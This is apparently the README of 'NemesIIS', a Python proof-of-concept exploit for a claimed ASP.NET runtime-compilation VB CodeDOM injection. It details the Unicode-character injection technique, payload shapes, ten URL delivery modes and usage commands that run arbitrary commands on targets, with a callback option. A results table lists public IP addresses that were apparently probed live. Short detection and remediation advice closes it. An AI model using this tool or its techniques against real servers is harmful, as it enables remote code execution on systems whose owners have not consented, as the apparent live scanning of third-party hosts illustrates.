# NemesIIS — CVE-2026-142748

> ASP.NET / .NET Framework runtime-compilation VB CodeDOM injection — a page compiled from an attacker-influenced virtual path executes attacker VB.

![status](https://img.shields.io/badge/status-local%20RCE%20proven-blueviolet)
![python](https://img.shields.io/badge/python-3.10%2B-blue)
![target](https://img.shields.io/badge/target-ASP.NET%20%2F%20.NET%20Framework-informational)
![scope](https://img.shields.io/badge/scope-authorized%20testing-red)

`nemesiis_ref.py` builds the malicious path segment, wraps it in one of nine delivery
shapes, and sends it at an ASP.NET page that is compiled at runtime. When the target's
.NET Framework predates the December 2026 CodeDOM sanitisation, the injected VB compiles
and runs as the app-pool identity.

> **Authorized use only.** Run this only against systems you own or have written
> permission to test.

---

## Contents

- [The bug](#the-bug)
- [Payload shapes](#payload-shapes)
- [Delivery modes](#delivery-modes)
- [Install](#install)
- [Usage](#usage)
- [Validation](#validation)
- [Live results and blockers](#live-results-and-blockers)
- [What a vulnerable target needs](#what-a-vulnerable-target-needs)
- [Detection and remediation](#detection-and-remediation)
- [Files](#files)

---

## The bug

`System.CodeDom.CodeLinePragma.FileName` is inserted verbatim into the VB source that
`Microsoft.VisualBasic.VBCodeGenerator` emits for ASP.NET runtime-compiled pages:

```vb
#ExternalSource("<FileName>",<Line>)
```

A file name containing a Unicode quotation mark (`U+201C` / `U+201D` / `U+FF02`) **and** a
line separator (`U+2028` / `U+2029` / `U+0085`) closes the pragma string and starts new VB
lines after the directive. The page compiler then compiles the attacker's code as part of
the page assembly.

Patched .NET Framework builds sanitise `CodeLinePragma.FileName` before emission. For the
same hostile input they emit:

```vb
#ExternalSource("",1)
```

That difference is the whole CVE. `--generator-check` reports which behaviour your
runtime has.

### Why fullwidth characters

The payload must survive as a URL path (and sometimes inside a cookieless `S(...)` token)
without a raw `"`, `+`, or `)`. The payload therefore uses fullwidth forms — `＂ ＋ （ ）`
and `U+201D` / `U+2028` — which the VB compiler accepts as their ASCII equivalents.
Verified with `vbc.exe`, not assumed.

---

## Payload shapes

| Shape | Size (decoded) | Pragma position | Notes |
|---|---|---|---|
| `statement` | ~115–132 | method level (`__BuildControlTree`) | for VPP-backed pages; response sink only |
| `short` | ~140 | class level (`Shared Sub New`) | no ASCII `)` `+` `/` `"`; cookieless-safe |
| `compact` | < 220 | class level | `Server.CreateObject`, fits `maxUrlLength=260` |
| `full` | ~594–728 | class level | `System.Diagnostics.Process`, any command |
| `published` | ≤ 254 | class + method via `#If P=0` / `#Const P=1` | WinSxS chain; optional command in header `X` |

`--universal` tries `statement`, `short`, `compact`, and `full` against every selected
mode and stops at the first marker. `--mode all` enables it automatically.

---

## Delivery modes

| Mode | Request shape |
|---|---|
| `multidot` | `/<payload>/.../<page>` |
| `cookieless` | `/(S(<payload>))/.../<page>` |
| `cookieless-safe` | `/(S(x))/<payload>/.../<page>` |
| `dotspace` | `/(S(<payload>))/..%20/<page>` |
| `token-multidot` | `/(S(x))(S(<payload>))/.../<page>` |
| `token-dotspace` | `/(S(x))(S(<payload>))/..%20/<page>` |
| `pathinfo` | `/<page>/<payload>/...` |
| `direct` | `/<payload>/<page>` |
| `direct-file` | `/<payload>.aspx` |
| `winsxs` | `/(X(A))/<uniq>:<payload>/...×7/Windows/WinSxS/<webadmin>/default.aspx/` + `s`×40 + `/..?` + `\..`×14 + `?x` |

The first modes rely on path reduction (or the legacy cookieless parser) to map the request
to a real page while keeping the payload in the compiler's file name. `winsxs` is the
stock-IIS chain: a real WinSxS ASP.NET WebAdmin page, long-path padding, and the `X` request
header carrying the command so the filename component stays under 255 characters.

Output sinks: `response` (body and `X-Marker`), `callback` (`--listen`, query-string
callback), and `file` (`--sink file`, writes into the app directory).

---

## Install

```bash
git clone <your-private-repo-url> nemesiis
cd nemesiis
python -m venv .venv && . .venv/bin/activate   # Windows: .venv\Scripts\activate
pip install requests        # optional; stdlib fallback works
```

The PoC itself is pure Python 3.10+.

Local proofs need **Windows** with .NET Framework 4.x:

- `vbc.exe` — used by `--self-test` and `--mock` (path auto-detected under
  `%WINDIR%\Microsoft.NET\Framework64\v4.0.30319\`)
- `csc.exe` + `codomprobe.cs` — used by `--generator-check` to build the probe

No .NET SDK is required.

---

## Usage

```bash
# 1. Compiler breakout, with the real VB compiler
python -X utf8 nemesiis_ref.py --self-test

# 2. Is this runtime's CodeDOM generator patched?
python -X utf8 nemesiis_ref.py --generator-check

# 3. End-to-end over HTTP: URL -> payload -> vbc -> command output
python -X utf8 nemesiis_ref.py --mock

# 4. Print every URL without sending
python -X utf8 nemesiis_ref.py -t http://HOST:PORT/ --mode all --dry-run

# 5. Live sweep
python -X utf8 nemesiis_ref.py -t http://HOST:PORT/ --mode all -c whoami --timeout 12

# 6. Stock IIS chain only
python -X utf8 nemesiis_ref.py -t http://HOST/ --mode winsxs -c whoami

# 7. Callback sink
python -X utf8 nemesiis_ref.py -t http://HOST/ --listen --callback-host <your-ip>
```

### Key flags

| Flag | Meaning |
|---|---|
| `-t / -c` | target URL and command |
| `--mode` | `all`, `winsxs`, `direct`, `direct-file`, `multidot`, `cookieless`, `cookieless-safe`, `dotspace`, `token-multidot`, `token-dotspace`, `pathinfo` |
| `--page` | page appended when the target path ends in `/` (default `Default.aspx`) |
| `--statement` / `--short` / `--compact` | force one payload shape |
| `--universal` | sweep all shapes per mode |
| `--sink` | `response` (default), `callback`, `file` |
| `--listen` | start a local callback listener |
| `--winsxs-dir` | WinSxS WebAdmin directory (repeatable / comma list) |
| `--app-root` / `--path-prefix` | override the compile root / request prefix |
| `--marker` | success marker (default `PWNED-`) |
| `--dry-run` | build and print, send nothing |
| `--self-test` | local compiler proof |
| `--generator-check` | patched vs vulnerable CodeDOM generator |
| `--mock` | local mock ASP.NET target |
| `-H, --header` | extra `Name: value` (cookies, bearer tokens) |

Exit codes for `--generator-check`: `1` patched, `0` vulnerable and executed, `2` probe
unavailable.

### Example result (`--mock`)

```
[*] mock target: http://127.0.0.1:8099/
[*] HTTP 200  Server='BaseHTTP/0.6 Python/3.14.3'  X-Powered-By='ASP.NET'  bytes=81
[+] COMMAND EXECUTED
zoro\zoro
[+] mock URL construction verified
```

---

## Validation

### 1. `--self-test` — compiler breakout

```
[*] payload bytes (decoded): 594
[*] unpatched CodeDOM output -> VB compiler result:
    PWNED-zoro\zoro
    PWNED-END
    ORIGINAL-CODE-RAN
[+] injected code executed: True
[*] patched CodeLinePragma output -> VB compiler result:
    ORIGINAL-CODE-RAN
[+] patched output blocked injection: True
[+] SELF-TEST PASS
```

The "unpatched" case is the pre-patch generator behaviour (raw insertion). That is the bug.

### 2. `--generator-check` — real public CodeDOM provider

`codomprobe.exe` calls `CodeDomProvider.CreateProvider("VisualBasic")` on a method whose
`LinePragma.FileName` is the payload:

```
benign  C:\inetpub\wwwroot\Default.aspx  ->  #ExternalSource("C:\inetpub\wwwroot\Default.aspx",1)
payload                                  ->  #ExternalSource("",1)
```

On the current host the payload is stripped — the December 2026 sanitisation is installed.

### 3. `--mock` — end-to-end over a real socket

Eight URLs, real HTTP, real `vbc` compile, real process:

```
[+] COMMAND EXECUTED
zoro\zoro
[+] mock URL construction verified
```

The only emulated component is the vulnerable generator behaviour — which is the bug.

---

## Live results and blockers

| Host | `multidot` | `cookieless` | `pathinfo` | `direct` | `direct-file` | `winsxs` |
|---|---|---|---|---|---|---|
| `58.27.215.66:80` (IIS 10) | 404 ASPX | 404 ASPX | 404 ASPX | 404 ASPX | 404 ASPX | 404 ASPX |
| `182.187.140.205:8090` (IIS 10) | 404 ASPX | 404 ASPX | 404 ASPX | 404 ASPX | 404 ASPX | connection reset |
| `14.195.180.45:8083` (IIS 8.5) | 404 ASPX | 400 http.sys | 404 ASPX | 404 ASPX | 404 ASPX | 404 ASPX |
| `103.178.113.58:82` (IIS 10, SolidCP) | 302→error page | 302→error page | **302→login (page compiled)** | 302→error page | 302→error page | 500 Runtime Error |

Why there is no live marker yet:

- **No page to compile.** Three hosts answer every `.aspx` shape with ASP.NET's 404 — the
  runtime never enters page compilation for the requested path.
- **WinSxS chain absent.** The stock chain needs a real `Windows/WinSxS/<webadmin>/default.aspx`
  under the app root; these are plain sites.
- **No multi-dot reduction.** On `103.178.113.58` the only shape that reaches compiled app
  code is `pathinfo` on the existing `Default.aspx`, and the app immediately redirects to
  its login page. `<payload>/.../Default.aspx` is treated as a literal, non-existent path.
- **The fix is present.** `--generator-check` shows the December 2026 sanitisation on this
  host; the same update level neutralises the raw pragma server-side.

---

## What a vulnerable target needs

1. .NET Framework **before** the December 2026 CodeDOM sanitisation.
2. A page **compiled at runtime** (not precompiled) and reachable anonymously.
3. `System.Web` available and `CreateObject` / `WScript.Shell` permitted — or a sink that
   does not need them.
4. Path normalisation that reduces `<payload>/.../<page>` (or the cookieless token) to the
   real page while keeping the payload in the compiler's file name.

---

## Detection and remediation

**Detect:** 302s or 500s carrying `aspxerrorpath=` with percent-encoded `%E2%80%A8`
(`U+2028`), `%EF%BC%82` (`U+FF02`), or `%E2%80%9C/%E2%80%9D` in the path; ASP.NET temp
compilation of pages whose virtual path does not exist on disk; `X-Marker`/`X` response
headers containing attacker-visible command output.

**Remediate:**

- apply the December 2026 .NET Framework update (CodeDOM `CodeLinePragma.FileName`
  sanitisation);
- do not let user-controlled virtual paths reach the page compiler — normalise and validate
  before `BuildManager` resolution;
- disable `CreateObject` / `WScript.Shell` in the worker process and run the app pool under
  a low-privilege identity;
- monitor the ASP.NET temp directory for unexpected compilation units.

---

## Files

| File | Purpose |
|---|---|
| `nemesiis_ref.py` | full PoC: payload shapes, nine modes, WinSxS chain, sinks, `--self-test`, `--mock`, `--generator-check` |
| `codomprobe.cs` / `codomprobe.exe` | calls the real public CodeDOM provider and dumps the generated pragma |
| `probe_matrix.py` | per-host, per-shape live matrix used for the results table |
| `probe_103.py` | focused probe of the one host that reaches compiled app code |
| `nemesiis_poc.py` | earlier standalone PoC (methods a/b/pad, `--diagnose`, `--explain`) — reference only |

## Legal

Provided for authorized security testing, research, and education. You are responsible for
complying with the laws of your jurisdiction and for obtaining permission before testing any
system. The authors accept no liability for misuse or damage.
